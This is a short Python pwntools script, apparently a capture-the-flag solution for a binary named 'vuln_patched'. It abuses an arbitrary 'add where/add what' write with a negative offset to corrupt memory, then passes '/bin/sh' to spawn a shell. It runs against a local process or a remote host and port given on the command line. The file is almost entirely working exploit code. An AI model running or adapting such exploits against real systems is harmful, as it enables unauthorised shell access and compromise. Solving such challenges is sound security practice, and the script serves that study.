from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vuln_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def add(offset, value):
    sla(b'add where? ', offset)
    sla(b'add what? ', value)

def main():
    add(str(-0x49).encode(), str(0xd6f0).encode())
    sla(b'add where? ', b'/bin/sh\x00')
    check()

if __name__ == "__main__":
    main()
